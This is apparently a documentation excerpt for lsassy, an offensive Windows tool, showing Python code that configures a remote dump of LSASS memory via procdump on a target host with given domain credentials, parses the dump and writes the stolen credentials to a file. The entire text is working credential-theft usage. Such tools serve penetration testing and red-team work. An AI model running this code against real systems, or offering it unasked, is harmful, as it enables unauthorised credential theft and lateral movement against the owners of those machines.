You can tweak **lsassy** behavior using Options. Each step has its options.

```python
from lsassy import Lsassy, Logger, Dumper, Parser, Writer
# from lsassy import *

log_options = Logger.Options(verbosity=2, quiet=False)
dump_options = Dumper.Options(method=2, dumpname="lsass.dmp", procdump="/opt/Sysinternals/procdump.exe")
parse_options = Parser.Options(raw=True)
write_option = Writer.Options(format="pretty", output_file="/tmp/credentials.txt")

lsassy = Lsassy(
    hostname="192.168.1.122",
    username="pixis",
    domain="adsec.local",
    password="h4cknd0",
    log_options=log_options,
    dump_options=dump_options,
    parse_options=parse_options,
    write_options=write_option
)

credentials = lsassy.get_credentials()

for credential in credentials:
    print("Do some stuff")
```

More details about these options in [Standalone lsassy advanced usage](https://github.com/Hackndo/lsassy/wiki/Lsassy-Advanced-Usage) page.